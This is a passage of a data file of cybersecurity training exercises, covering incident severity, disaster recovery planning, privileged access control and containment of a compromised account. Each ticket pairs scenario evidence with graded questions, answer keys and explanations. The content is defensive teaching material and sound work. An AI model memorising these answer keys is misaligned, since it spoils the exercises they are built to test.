          { id: "ws", label: "One workstation was infected and has been isolated", cells: [{ id: "ws", column: "Level" }] },
          { id: "admin", label: "An administrator account was used from an unexpected country", cells: [{ id: "admin", column: "Level" }] },
          { id: "ransom", label: "Ransomware is encrypting the shared drive and spreading", cells: [{ id: "ransom", column: "Level" }] },
        ],
        options: [
          { id: "low", label: "Low" },
          { id: "medium", label: "Medium" },
          { id: "high", label: "High" },
          { id: "critical", label: "Critical" },
        ],
        answer: { click: "low", ws: "medium", admin: "high", ransom: "critical" },
        explanation:
          "Lesson 4: the rating follows impact and scope, with urgency added. A contained single workstation is Medium, a compromised admin account is High, and spreading ransomware or a core service down is Critical. Re-rate as you learn more, and rate up rather than down when unsure.",
      },
      {
        id: "clock",
        kind: "single",
        lesson: 4,
        prompt: "Helen asks how fast the plan must tell the regulator if patient personal data is breached (a UK business). What should the plan say?",
        options: [
          { id: "a", label: "Within 24 hours of the incident starting, whatever has been learned." },
          { id: "b", label: "Within 30 days, after the review is finished." },
          { id: "c", label: "Generally within 72 hours of becoming aware of a personal data breach that is likely to risk people's rights, and ask legal advisers about other duties and contracts." },
          { id: "d", label: "Only if a patient complains." },
        ],
        answer: "c",
        explanation:
          "Lesson 4: UK and EU GDPR generally require notifying the regulator within 72 hours of becoming aware of a breach likely to risk people's rights. Other laws and contracts have their own clocks, so the plan sends personal-data incidents to legal quickly instead of guessing.",
      },
      {
        id: "paper-test",
        kind: "multi",
        lesson: 5,
        prompt: "Walk the 23:40 scenario on paper. Which gaps does it expose in the plan? Choose all that apply.",
        options: [
          { id: "list", label: "Nobody can read the contact list because it was on the affected server" },
          { id: "chat", label: "The team has no separate channel to talk if chat may be watched" },
          { id: "level", label: "Nobody has rated the incident: \"serious\" does not say who is woken or how fast" },
          { id: "data", label: "Patient records on the same server mean legal must be told, and the plan has no trigger for that" },
          { id: "color", label: "The ransom note is displayed in the wrong colour" },
        ],
        answer: ["list", "chat", "level", "data"],
        explanation:
          "Lesson 5: a tabletop exercise asks each person what they do, who they tell and what they need, and records every gap with an owner and a date. Here the contact list, out-of-band channel, severity levels and legal escalation trigger all fail. The colour of the note is irrelevant.",
      },
      {
        id: "framework",
        kind: "multi",
        lesson: 6,
        prompt: "The plan cites NIST SP 800-61 Rev. 2 (2012). How should it be brought in line with Rev. 3 and CSF 2.0? Choose all that apply.",
        options: [
          { id: "cite", label: "Cite NIST SP 800-61 Rev. 3 (2025) by name, revision and year" },
          { id: "map", label: "Add a column mapping each plan section to a CSF 2.0 function" },
          { id: "govern", label: "Name a plan owner, an approver and a review date, which is the Govern function" },
          { id: "improve", label: "Add a standing improvement step after incidents, exercises and near misses" },
          { id: "rewrite", label: "Throw away the lifecycle, because Rev. 3 makes it wrong" },
        ],
        answer: ["cite", "map", "govern", "improve"],
        explanation:
          "Lesson 6: Rev. 3 replaces Rev. 2 and ties incident response to CSF 2.0, whose functions are Govern, Identify, Protect, Detect, Respond and Recover. The activities still apply, so you add the mapping, owner and approval and continuous improvement without rewriting the plan.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "business-continuity-and-disaster-recovery",
    slug: "write-a-recovery-plan-for-one-system",
    ticket: {
      id: "REQ-4060",
      title: "Write a Recovery Plan for One System",
      priority: "High",
      from: "Aisha Rahman, Operations Director, Harbourlight Outfitters",
      request:
        "Our order system is the one thing we cannot be without. Do a short impact analysis, choose how we will recover it and write the plan so someone other than IT can follow it.",
      requirements: [
        "Use the evidence on this page: Aisha's email, the impact interview notes, the system facts, the vendor proposal, the draft plan and the last restore test.",
        "Complete all ten parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "email",
        title: "Aisha's email",
        kind: "email",
        body:
          "Subject: What happens if the order system dies?\n\nHi,\nLast month a storage fault took the order system down for two hours and the warehouse stood still. IT says we have nightly backups, so we are \"covered\". I am not convinced. I want one plan for the order system: what the business does while it is down, how IT brings it back, how fast and how much data we can afford to lose, and proof the plan works. I will print it and keep a copy at the warehouse office.\nThanks, Aisha",
      },
      {
        id: "interview",
        title: "Impact interview notes (Aisha, warehouse manager, finance)",
        kind: "note",
        body:
          "Order system, impact by time offline:\n  1 hour: orders are delayed, the warehouse waits\n  1 day: lost sales and customer complaints\n  3 days: contract penalties and our two largest trade customers leave\nAisha: \"We cannot survive more than 3 days without it. We want it working again within 12 hours, which leaves time to check it and restart the warehouse. We can re-key at most 30 minutes of orders by hand; more than that and we lose track of what was shipped.\"\nFinance: costs are roughly the same for every extra hour after the first day.\nIT estimate of the damage: none supplied; IT did not attend the interview.",
      },
      {
        id: "facts",
        title: "Order system facts",
        kind: "table",
        body:
          "Item                         Detail\nApplication server           app-orders-01.example.internal\nDatabase                     db-orders-01.example.internal (about 2 TB)\nDepends on                   identity service, DNS, payment provider, network link\nBackup                       one full backup every night at 01:00, stored on the server in the same room\nLast restore test            none until the test in this ticket (see test result)\nStandby                      none\nRecovery site                none chosen; the head office is at 192.0.2.0/24, a rented site would use 198.51.100.0/24",
      },
      {
        id: "proposal",
        title: "Vendor proposal for recovery",
        kind: "note",
        body:
          "Proposal from the hosting vendor:\n  1. Standby order servers in the same server room, on the same power feed, replicating the database continuously.\n  2. The standby counts as our backup, so the nightly job can stop.\n  3. Licences, network addressing and firewall rules for the standby are \"to be agreed later\".\n  4. Optional: a hot duplicate site that takes over within minutes, at roughly four times the price.\n  5. Optional: a warm site with hardware ready and data replicated, back in about a day or less.",
      },
      {
        id: "draft",
        title: "IT's draft plan (outline)",
        kind: "note",
        body:
          "Stored on: \\\\fs01.example.internal\\IT\\plans\\orders.docx (the only copy)\nStep 4: Restore the server.\nSection 6: Break-glass admin account: recovery-admin, password written here.\nSection 7: Contacts: phone numbers for the IT team, with owners and a named lead for each step.\nPlan sections include a one-page quick start with the first five actions of the first hour.\nSteps are numbered, each with a command or runbook link and an expected result.\nVerification section: none.",
      },
      {
        id: "test",
        title: "Result of the first restore test",
        kind: "log",
        body:
          "Restore test: the most recent nightly backup was restored to a separate host (db-recovery-01.example.internal).\nData restored:       2 TB\nTime taken:          14 hours\nNewest order found:  the evening before (about 23 hours before the test started)\nBackup job status:   \"success\" every night for the past year",
      },
    ],
    parts: [
      {
        id: "bc-dr",
        kind: "table",
        lesson: 1,
        prompt: "Aisha wants \"a plan\", but the words mean different things. For each item, pick what it is.",
        columns: ["Item", "What it is"],
        rows: [
          { id: "paper", label: "The warehouse takes orders on paper while the order system is down", cells: [{ id: "paper", column: "What it is" }] },
          { id: "restore", label: "IT rebuilds the order database on db-recovery-01", cells: [{ id: "restore", column: "What it is" }] },
          { id: "job", label: "The nightly backup job that reports \"success\"", cells: [{ id: "job", column: "What it is" }] },
          { id: "design", label: "Designing the order system so a single failure does not stop it", cells: [{ id: "design", column: "What it is" }] },
        ],
        options: [
          { id: "bcp", label: "Business continuity: keeping the business running" },
          { id: "dr", label: "Disaster recovery: restoring IT systems and data" },
          { id: "ingredient", label: "One ingredient of a plan, not a plan" },
          { id: "resilience", label: "Resilience: withstanding and recovering from disruption" },
        ],
        answer: { paper: "bcp", restore: "dr", job: "ingredient", design: "resilience" },
        explanation:
          "Lesson 1: the business continuity plan says how work carries on (orders on paper) and the DR plan says how IT systems come back (the rebuilt database). Resilience is the wider goal of designing for failure. A backup is only one ingredient, which is why \"we have backups\" is not a plan.",
      },
      {
        id: "bia",
        kind: "table",
        lesson: 2,
        prompt: "Read the impact interview. Set the three numbers for the order system by picking a value for each.",
        columns: ["Number", "Value"],
        rows: [
          { id: "mtd", label: "MTD: the longest the business can survive without the order system", cells: [{ id: "mtd", column: "Value" }] },
          { id: "rto", label: "RTO: how long until service must be restored", cells: [{ id: "rto", column: "Value" }] },
          { id: "rpo", label: "RPO: how much data loss, as time, is acceptable", cells: [{ id: "rpo", column: "Value" }] },
        ],
        options: [
          { id: "30m", label: "30 minutes" },
          { id: "12h", label: "12 hours" },
          { id: "3d", label: "3 days" },
          { id: "1h", label: "1 hour" },
        ],
        answer: { mtd: "3d", rto: "12h", rpo: "30m" },
        explanation:
          "Lesson 2: the MTD is the longest the business can survive (3 days), the RTO is a shorter target with room left to check and restart (12 hours), and the RPO is data loss measured as time (30 minutes of orders). Mixing up RTO and RPO is the mistake the lesson warns about, and the numbers came from the business owner, not from an IT guess.",
      },
      {
        id: "gaps",
        kind: "multi",
        lesson: 2,
        prompt: "Compare the targets with the system facts and the restore test. Which are real gaps? Choose all that apply.",
        options: [
          { id: "rpo", label: "RPO gap: one nightly backup can lose a whole day of orders against a 30-minute RPO" },
          { id: "rto", label: "RTO gap: restoring 2 TB took 14 hours against a 12-hour RTO" },
          { id: "room", label: "The only backup is stored in the same room as the system it protects" },
          { id: "mtd", label: "MTD gap: 14 hours already exceeds the 3-day tolerable downtime" },
          { id: "ok", label: "No gap, because the backup job reports \"success\"" },
        ],
        answer: ["rpo", "rto", "room"],
        explanation:
          "Lesson 2: check a target against reality. A 30-minute RPO with nightly backups is a gap, not a plan. Lesson 3 adds that a strategy fails on paper if the restore time is longer than the RTO, and that a copy in the same place as the system is not offsite. A job showing success proves nothing about restores, and 14 hours is far inside the 3-day MTD.",
      },
      {
        id: "sites",
        kind: "table",
        lesson: 3,
        prompt: "The vendor mentions recovery sites. Pick the type of site each description fits.",
        columns: ["Description", "Site"],
        rows: [
          { id: "empty", label: "Space with power and network but little or no equipment; takes days or weeks to bring up", cells: [{ id: "empty", column: "Site" }] },
          { id: "ready", label: "Hardware and connectivity ready, data restored or replicated; back in hours to a day or two", cells: [{ id: "ready", column: "Site" }] },
          { id: "dupe", label: "Fully equipped duplicate that can take over within minutes using continuous replication", cells: [{ id: "dupe", column: "Site" }] },
        ],
        options: [
          { id: "cold", label: "Cold site" },
          { id: "warm", label: "Warm site" },
          { id: "hot", label: "Hot site" },
        ],
        answer: { empty: "cold", ready: "warm", dupe: "hot" },
        explanation:
          "Lesson 3: a cold site is cheap and slow, a warm site has hardware and recent data ready, and a hot site is a duplicate that takes over in minutes and costs the most. Faster recovery costs more, so the strategy follows the targets.",
      },
      {
        id: "strategy",
        kind: "single",
        lesson: 3,
        prompt: "Which recovery strategy fits the order system's targets (12-hour RTO, 30-minute RPO) without overspending?",
        options: [
          { id: "a", label: "A warm site with data replicated to it, plus regular point-in-time backups, one copy offsite or offline" },
          { id: "b", label: "A hot site, because the order system is important" },
          { id: "c", label: "A cold site, because it is the cheapest" },
          { id: "d", label: "Keep the nightly backup and add nothing, because it is already stored" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: replication gives the low RPO and a warm site can be running within the 12-hour RTO. Point-in-time backups are still needed because replication also copies corruption and ransomware, and the 3-2-1 rule asks for one copy offsite or offline. A hot site buys minutes the owner does not need, a cold site takes days to weeks and breaks the RTO, and the nightly backup alone has the gaps found earlier.",
      },
      {
        id: "faults",
        kind: "multi",
        lesson: 3,
        prompt: "Which points in the vendor's proposal are faults to fix before signing? Choose all that apply.",
        options: [
          { id: "place", label: "The standby is in the same room, on the same power feed, as the primary" },
          { id: "backup", label: "The standby is treated as the backup, so the nightly job can stop" },
          { id: "later", label: "Licences, network addressing and firewall rules for the standby are left \"to be agreed later\"" },
          { id: "warm", label: "The recovery option is a warm site rather than a hot one" },
          { id: "offline", label: "Point-in-time backups with an offline or immutable copy are kept as well" },
        ],
        answer: ["place", "backup", "later"],
        explanation:
          "Lesson 3: a standby in the same building, power feed or availability zone fails with the primary. Replication is not backup because it copies mistakes and ransomware. Licences, addressing and firewall rules at the recovery site are easy to forget. Choosing warm over hot is the right match to the tier, and keeping an offline or immutable copy is good practice.",
      },
      {
        id: "draft",
        kind: "multi",
        lesson: 4,
        prompt: "Review IT's draft plan. Which problems must be fixed? Choose all that apply.",
        options: [
          { id: "single", label: "The only copy is on the file server that fails in the disaster; keep printed, offline and off-network copies" },
          { id: "vague", label: "\"Restore the server\" is general: each step needs a command or runbook link, a location, an owner and an expected result" },
          { id: "secret", label: "The break-glass password is written in the document; point to the vault instead" },
          { id: "verify", label: "There is no verification section, so users could return to a system with missing data" },
          { id: "quick", label: "The plan has a one-page quick start; remove it to keep the plan short" },
        ],
        answer: ["single", "vague", "secret", "verify"],
        explanation:
          "Lesson 4: a plan must be stored where it can be found when systems are down, written as numbered testable actions, free of secrets (the break-glass account lives in a vault) and must say how recovery is verified. The quick start of the first five actions is a feature to keep.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 4,
        prompt: "The trigger is ransomware on the order servers. Put the recovery steps in the order the plan should list them.",
        items: [
          { id: "verify", label: "Verify the database answers and the row counts and newest order are correct" },
          { id: "restore", label: "Restore the orders database on a clean host from the most recent clean backup and record the timestamp" },
          { id: "return", label: "Let users return and send the update to staff and customers" },
          { id: "activate", label: "The named person declares the disaster, because the activation criteria are met" },
          { id: "review", label: "Fail back when the primary is repaired and hold a review afterwards" },
          { id: "deps", label: "Bring up the dependencies: network, identity, DNS and storage" },
          { id: "contain", label: "Contain and investigate first, and confirm the intruder is removed" },
        ],
        answer: ["activate", "contain", "deps", "restore", "verify", "return", "review"],
        explanation:
          "Lesson 4: the plan starts from its activation criteria, and in a ransomware case you contain and investigate before recovering onto clean systems, because restoring before the intruder is removed can reinfect the environment. Dependencies come first, then the system and data, then verification before users return, and finally the return to normal and a review.",
      },
      {
        id: "tests",
        kind: "table",
        lesson: 5,
        prompt: "Aisha wants proof the plan works. Match each kind of test to what it is.",
        columns: ["What it is", "Test"],
        rows: [
          { id: "read", label: "Owners read the plan and check contacts and details are current", cells: [{ id: "read", column: "Test" }] },
          { id: "table", label: "A facilitator talks the team through a scenario and they discuss it, touching no systems", cells: [{ id: "table", column: "Test" }] },
          { id: "rest", label: "A backup is recovered to a separate system and the data is checked", cells: [{ id: "rest", column: "Test" }] },
          { id: "full", label: "The primary is taken down for real; the most realistic and riskiest", cells: [{ id: "full", column: "Test" }] },
        ],
        options: [
          { id: "readthrough", label: "Read-through or checklist review" },
          { id: "tabletop", label: "Tabletop exercise" },
          { id: "restore", label: "Restore test" },
          { id: "interruption", label: "Full interruption" },
          { id: "failover", label: "Failover test" },
        ],
        answer: { read: "readthrough", table: "tabletop", rest: "restore", full: "interruption" },
        explanation:
          "Lesson 5: tests run from light to heavy. A read-through checks the paper, a tabletop discusses a scenario, a restore test is the only way to know backups work, and a full interruption is only for mature teams. A failover test, which switches service to the standby, is a different test.",
      },
      {
        id: "followup",
        kind: "multi",
        lesson: 5,
        prompt: "The restore test took 14 hours against a 12-hour RTO and the newest order was almost a day old. What should happen next? Choose all that apply.",
        options: [
          { id: "record", label: "Record the actual recovery time and data loss against the RTO and RPO" },
          { id: "list", label: "Put the findings on an improvement list with an owner and a due date" },
          { id: "retest", label: "Test again after the fixes and after significant changes" },
          { id: "evidence", label: "Keep the result and test date as evidence for audits" },
          { id: "pass", label: "Mark the plan as passed, because the backup job showed \"success\" every night" },
          { id: "file", label: "File the findings and fix them next year" },
        ],
        answer: ["record", "list", "retest", "evidence"],
        explanation:
          "Lesson 5: record real times and data loss against the targets, track findings with an owner and a due date, and retest after fixes and significant changes. Keep results for audits and customer contracts. Treating a successful backup job as proof, or recording findings and never fixing them, are the common mistakes.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "privileged-access-management",
    slug: "control-administrator-access",
    ticket: {
      id: "CHG-4048",
      title: "Control Administrator Access",
      priority: "High",
      from: "Marcus Lee, Internal Auditor",
      request:
        "Our administrators do all their work with their daily accounts. Design a safer way to grant and watch administrator access, including what to do when the normal way in is broken.",
      requirements: [
        "Use the evidence on this page: the audit extract, the admin account list and the emergency access notes.",
        "Complete all nine parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "audit",
        title: "Marcus's audit extract",
        kind: "note",
        body:
          "Finding 1: the Domain Admins group has five members and nobody could say why each one is there.\nFinding 2: administrators read email and browse the web with the same account they use to administer servers.\nFinding 3: the network team shares one password for the switches. It is kept in a spreadsheet on a file share and has not changed in four years.\nFinding 4: audit logs are stored only on the servers the administrators manage.\nFinding 5: if the identity provider is down, nobody is sure how anyone would get in.",
      },
      {
        id: "admins",
        title: "Domain Admins members",
        kind: "table",
        body:
          "Account | Owner | Notes\na.khan | Aisha Khan, IT manager | Used for email and daily work as well\nsvc-backup | Backup software | Service account, password never changed since it was created\nnetops-shared | Network team and a vendor | One shared password for several people\nj.ortiz | Former engineer | Left eight months ago, account still enabled\nh.novak | Hana Novak, systems engineer | Separate account h.novak-adm exists but is not in use",
      },
      {
        id: "emergency",
        title: "Emergency access notes",
        kind: "note",
        body:
          "Today there is no emergency account. The idea on the table: store one very powerful account's password in the new password vault, and use the same account for urgent weekend jobs. The identity provider and the vault both sign in through the same single sign-on service. Management agrees to a one-page written procedure and a test every quarter.",
      },
    ],
    parts: [
      {
        id: "risks",
        kind: "multi",
        lesson: 1,
        prompt: "Which entries in the Domain Admins list are standing risks that the review should flag? Choose all that apply.",
        options: [
          { id: "leaver", label: "j.ortiz: a former engineer whose account is still enabled" },
          { id: "shared", label: "netops-shared: one shared password with no record of who used it" },
          { id: "service", label: "svc-backup: a service account with admin rights and a password nobody has rotated" },
          { id: "daily", label: "a.khan: an administrator using the same account for email and administration" },
          { id: "nonhuman", label: "svc-backup is a non-human account, so it is out of scope for an access review" },
          { id: "five", label: "The group has only five members, which is too few to be worth reviewing" },
        ],
        answer: ["leaver", "shared", "service", "daily"],
        explanation:
          "Lesson 1: the list of privileged accounts must include service accounts, vendor and shared accounts and the accounts of leavers. Standing privilege that nobody reviews, shared passwords that never change and admin rights used for email are the failures the lesson names.",
      },
      {
        id: "split",
        kind: "table",
        lesson: 2,
        prompt: "After the change, which account should each task use? Pick one for each.",
        columns: ["Task", "Account"],
        rows: [
          { id: "email", label: "Reading email and browsing the web", cells: [{ id: "email", column: "Account" }] },
          { id: "dns", label: "Changing DNS settings on a server", cells: [{ id: "dns", column: "Account" }] },
          { id: "group", label: "Adding a user to the Server Admins group", cells: [{ id: "group", column: "Account" }] },
          { id: "chat", label: "Joining a video meeting and editing documents", cells: [{ id: "chat", column: "Account" }] },
        ],
        options: [
          { id: "everyday", label: "The everyday account (for example h.novak)" },
          { id: "admin", label: "The separate admin account (for example h.novak-adm), from an administration workstation" },
          { id: "shared", label: "A shared administrator account" },
          { id: "local", label: "A local administrator on the person's own laptop" },
        ],
        answer: { email: "everyday", dns: "admin", group: "admin", chat: "everyday" },
        explanation:
          "Lesson 2: everyday work (email, web, documents, chat) is where phishing arrives, so it uses a normal account. Administration uses a distinct admin account that has no mailbox and is used only from trusted administration machines.",
      },
      {
        id: "adminrules",
        kind: "multi",
        lesson: 2,
        prompt: "Which settings belong on the new admin accounts? Choose all that apply.",
        options: [
          { id: "nomail", label: "No mailbox, and no email or web browsing with the account" },
          { id: "mfa", label: "MFA, preferably phishing-resistant such as a FIDO2 security key" },
          { id: "password", label: "A different, strong credential from the everyday account" },
          { id: "where", label: "Sign-in allowed only on trusted administration machines" },
          { id: "same", label: "The same password as the everyday account, so people do not forget it" },
          { id: "anywhere", label: "Permission to sign in on any workstation, for convenience" },
        ],
        answer: ["nomail", "mfa", "password", "where"],
        explanation:
          "Lesson 2: admin accounts have no mailbox, use stronger sign-in with MFA, have their own credential and sign in only on trusted machines. Reusing the password or letting the account sign in anywhere defeats the separation and tiering.",
      },
      {
        id: "vault",
        kind: "single",
        lesson: 3,
        prompt: "Finding 3: the network team shares one switch password kept in a spreadsheet. What is the best fix?",
        options: [
          { id: "a", label: "Put it in a privileged vault: people check the credential out after proving who they are, each checkout is logged, and the password rotates after use." },
          { id: "b", label: "Choose a longer shared password and keep the spreadsheet, but restrict who can open it." },
          { id: "c", label: "Email the password to each engineer every month so everyone has the current one." },
          { id: "d", label: "Give the shared account permanent access for seven days at a time and call it just-in-time." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a vault ties each use of a shared credential to a person, logs it, can require approval and can rotate the password after each use. Leaving the old spreadsheet in place, or granting days of access, keeps the standing risk.",
      },
      {
        id: "controls",
        kind: "table",
        lesson: 3,
        prompt: "Match each problem to the control that fits it best.",
        columns: ["Problem", "Control"],
        rows: [
          { id: "standing", label: "Five people hold Domain Admin all day, though most only need it a few times a month", cells: [{ id: "standing", column: "Control" }] },
          { id: "svc", label: "svc-backup has a password that nobody dares change", cells: [{ id: "svc", column: "Control" }] },
          { id: "vendor", label: "A vendor and the network team share one credential", cells: [{ id: "vendor", column: "Control" }] },
          { id: "scope", label: "A helpdesk technician only needs to restart one service", cells: [{ id: "scope", column: "Control" }] },
        ],
        options: [
          { id: "jit", label: "Just-in-time access with approval and automatic expiry" },
          { id: "gmsa", label: "A group managed service account, so no person knows or types the password" },
          { id: "vaultco", label: "Vault checkout with logging and rotation" },
          { id: "jea", label: "Just-enough access limited to that one task" },
          { id: "longer", label: "A longer password in the same spreadsheet" },
        ],
        answer: { standing: "jit", svc: "gmsa", vendor: "vaultco", scope: "jea" },
        explanation:
          "Lesson 3: just-in-time access removes standing privilege, managed service accounts remove the password people fear to rotate, the vault handles shared credentials, and just-enough access limits scope to the task.",
      },
      {
        id: "alerts",
        kind: "multi",
        lesson: 4,
        prompt: "Which alerts should go into the SIEM for privileged accounts? Choose all that apply.",
        options: [
          { id: "group", label: "A new member added to a privileged group (Windows events 4728 or 4732)" },
          { id: "cleared", label: "The audit log being cleared (event 1102)" },
          { id: "workstation", label: "An admin account signing in on an ordinary workstation" },
          { id: "hours", label: "An admin account signing in outside its normal hours or from a new place" },
          { id: "everylogon", label: "Every successful sign-in by every user in the company" },
          { id: "fileopen", label: "Every file opened on the shared drive" },
        ],
        answer: ["group", "cleared", "workstation", "hours"],
        explanation:
          "Lesson 4: alert on a short list of privileged-account events, such as group changes, cleared logs, admin use on ordinary workstations and unusual sign-ins. Alerting on everything buries the real alert in noise.",
      },
      {
        id: "logs",
        kind: "single",
        lesson: 4,
        prompt: "Finding 4: audit logs sit only on the servers the administrators manage. What should change?",
        options: [
          { id: "a", label: "Forward the logs to the SIEM, and route sensitive administration through a jump host that records sessions, so an administrator cannot erase the evidence." },
          { id: "b", label: "Keep the logs where they are and tell administrators not to delete them." },
          { id: "c", label: "Record video of every session on every system and keep it forever." },
          { id: "d", label: "Turn logging off on the servers so there is nothing to tamper with." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: logs kept only on a system an admin controls can be cleared by that admin. A jump host gives one place to log and record, and recordings need a retention period, restricted viewing and a policy staff are told about.",
      },
      {
        id: "where",
        kind: "single",
        lesson: 5,
        prompt: "Finding 5: where should the break-glass account's password be kept? The vault and the identity provider share the same sign-in service.",
        options: [
          { id: "a", label: "Offline and sealed, for example in a safe, with dual control, and not in the vault or directory it is meant to rescue." },
          { id: "b", label: "In the new password vault, so it is always one click away." },
          { id: "c", label: "In the IT team's chat channel, so anyone on call can find it." },
          { id: "d", label: "In Aisha's head, because fewer copies means less risk." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: the credentials are long, random and kept offline, with dual control. They must not sit in the system that may be down, because the account exists for the day that system cannot be reached.",
      },
      {
        id: "steps",
        kind: "order",
        lesson: 5,
        prompt: "Put the break-glass procedure in order.",
        items: [
          { id: "rotate", label: "Sign out, change the credentials and seal the new ones" },
          { id: "use", label: "Sign in, make only the fix, and log each action against the ticket" },
          { id: "review", label: "Review the use and correct the written procedure" },
          { id: "confirm", label: "Confirm the emergency is real and get approval from the named approvers" },
          { id: "retrieve", label: "Retrieve the sealed credentials with two people present" },
        ],
        answer: ["confirm", "retrieve", "use", "rotate", "review"],
        explanation:
          "Lesson 5: using a break-glass account is an event. It needs a reason and approval, dual control, logging, an immediate change of credentials afterwards and a review of how the procedure worked. Its use also raises an alert to more than one person.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "containment-eradication-and-recovery",
    slug: "contain-a-compromised-account",
    ticket: {
      id: "INC-4056",
      title: "Contain a Compromised Account",
      priority: "Critical",
      from: "SOC Queue, auto-generated",
      request:
        "A staff account is signing in from two countries within minutes. Contain it and restore it safely.",
      requirements: [
        "Use the evidence on this page: the alert, the sign-in log, the mailbox and account review, and the manager's note.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "alert",
        title: "Alert INC-4056",
        kind: "note",
        body:
          "Account: jlee@corp.example (Finance)\nRule: impossible travel\nFirst sign-in 08:02 UTC from 198.51.100.20 (office country)\nSecond sign-in 08:09 UTC from 203.0.113.77 (another country)\nStatus: open, no analyst has acted yet",
      },
      {
        id: "signins",
        title: "Sign-in log (UTC)",
        kind: "log",
        body:
          "08:02 jlee  198.51.100.20  MFA passed  Outlook on office laptop\n08:09 jlee  203.0.113.77   MFA passed  Browser, new device\n08:11 jlee  203.0.113.77   token issued to unknown app 'Mail Sync Helper'\n08:14 jlee  203.0.113.77   mailbox rule created\n08:20 jlee  203.0.113.77   10 files read in Finance share",
      },
      {
        id: "review",
        title: "Account and mailbox review",
        kind: "table",
        body:
          "Item | Finding\nInbox rule 'Archive' | Forwards mail containing 'invoice' to an outside address\nMFA methods | A phone number the user does not recognise was added at 08:10\nApp consents | 'Mail Sync Helper' granted read access to mail\nRoot cause | Password reused from a breached site; the account had MFA but the user approved a prompt\nLog retention | Sign-in logs kept for 30 days",
      },
      {
        id: "manager",
        title: "Note from the Finance manager",
        kind: "email",
        body:
          "Subject: Jo Lee's account\n\nJo is on leave until Monday and is not using the laptop. Please do not block anyone else in Finance. Month-end payments are due on Thursday, so Jo's mailbox needs to be back by then. Let me know when it is safe.\nMarcus Ford, Finance Manager",
      },
    ],
    parts: [
      {
        id: "strategy",
        kind: "single",
        lesson: 1,
        prompt: "Which containment choice fits this incident best?",
        options: [
          { id: "a", label: "Restrict the one account now: disable it, revoke its sessions, and leave other Finance users working." },
          { id: "b", label: "Shut down the whole Finance file share and all Finance accounts until the investigation is over." },
          { id: "c", label: "Only monitor the attacker for a week to learn their goals." },
          { id: "d", label: "Delete the account so it cannot be used again." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: weigh business impact against the risk of spread. The attacker is reading files and has set a forwarding rule, so waiting is risky, and shutting down everything is wider than needed. Prefer reversible actions such as disable rather than delete.",
      },
      {
        id: "layers",
        kind: "multi",
        lesson: 2,
        prompt: "Which actions contain the account itself? Choose all that apply.",
        options: [
          { id: "disable", label: "Disable the account so new sign-ins are blocked" },
          { id: "revoke", label: "Revoke the account's sign-in sessions and refresh tokens" },
          { id: "reset", label: "Reset the credentials (after the account is blocked)" },
          { id: "isolate", label: "Network-isolate the office laptop only" },
          { id: "email", label: "Email Jo to ask whether she was travelling" },
        ],
        answer: ["disable", "revoke", "reset"],
        explanation:
          "Lesson 2: account containment has three layers: disable, end active sessions, and reset credentials. Isolating the laptop does nothing about the attacker's session from another country, and asking from the compromised mailbox is not a safe channel.",
      },
      {
        id: "order1",
        kind: "order",
        lesson: 6,
        prompt: "Put the identity containment steps in the order the lessons give.",
        items: [
          { id: "reset", label: "Reset the password and re-enable with fresh MFA" },
          { id: "persist", label: "Remove persistence: rule, MFA method, app consent" },
          { id: "stop", label: "Stop access: disable sign-in and revoke sessions" },
          { id: "evidence", label: "Export sign-in and audit logs" },
        ],
        answer: ["stop", "evidence", "persist", "reset"],
        explanation:
          "Lesson 6: first stop access, then preserve evidence, then remove persistence, then reset credentials and restore access. Resetting the password first can warn the attacker, and a password reset alone leaves persistence in place.",
      },
      {
        id: "evidence",
        kind: "multi",
        lesson: 3,
        prompt: "Which are correct evidence-handling steps for this case? Choose all that apply.",
        options: [
          { id: "export", label: "Export the sign-in and audit logs now, because they are kept for only 30 days" },
          { id: "utc", label: "Record each action with a UTC time in the incident timeline" },
          { id: "hash", label: "Hash exported files and work from copies" },
          { id: "reboot", label: "Reboot the office laptop to clear it" },
          { id: "delete", label: "Delete the inbox rule before taking a screenshot of it" },
        ],
        answer: ["export", "utc", "hash"],
        explanation:
          "Lesson 3: export logs before they roll off, keep a UTC timeline, and show integrity with a hash and work on copies. Rebooting destroys volatile evidence, and removing the rule before recording it destroys what you needed to show.",
      },
      {
        id: "persistence",
        kind: "table",
        lesson: 4,
        prompt: "Decide what to do with each thing the attacker left behind.",
        columns: ["Finding", "Action"],
        rows: [
          { id: "rule", label: "Inbox rule 'Archive' forwarding invoice mail outside", cells: [{ id: "rule", column: "Action" }] },
          { id: "mfa", label: "Unrecognised phone number added as an MFA method", cells: [{ id: "mfa", column: "Action" }] },
          { id: "app", label: "'Mail Sync Helper' app consent", cells: [{ id: "app", column: "Action" }] },
          { id: "cause", label: "Password reused from a breached site", cells: [{ id: "cause", column: "Action" }] },
        ],
        options: [
          { id: "removerule", label: "Record it, then remove the rule" },
          { id: "removemfa", label: "Remove the method and let the user register their own" },
          { id: "revokeapp", label: "Revoke the consent and remove the app's access" },
          { id: "rootcause", label: "Fix the root cause: a new unique password, with MFA that resists prompt approval, and user guidance" },
          { id: "leave", label: "Leave it; the password reset will clear it" },
        ],
        answer: { rule: "removerule", mfa: "removemfa", app: "revokeapp", cause: "rootcause" },
        explanation:
          "Lesson 4: persistence such as mail rules, added MFA methods and app consents survives a password reset, so each must be found and removed. Eradication also fixes the root cause, or the attacker returns.",
      },
      {
        id: "scope",
        kind: "single",
        lesson: 4,
        prompt: "The attacker read 10 files in the Finance share. What should the team do about scope?",
        options: [
          { id: "a", label: "Search the logs of other accounts and hosts for the same indicators, such as the address 203.0.113.77 and the app name, and review what the account touched." },
          { id: "b", label: "Assume this was the only affected account because only one alert fired." },
          { id: "c", label: "Rebuild every Finance laptop immediately." },
          { id: "d", label: "Close the incident once the account is disabled." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: scope before you clean. Search other hosts and accounts for the same indicators of compromise, because one affected account is often not the only one.",
      },
      {
        id: "recovery",
        kind: "multi",
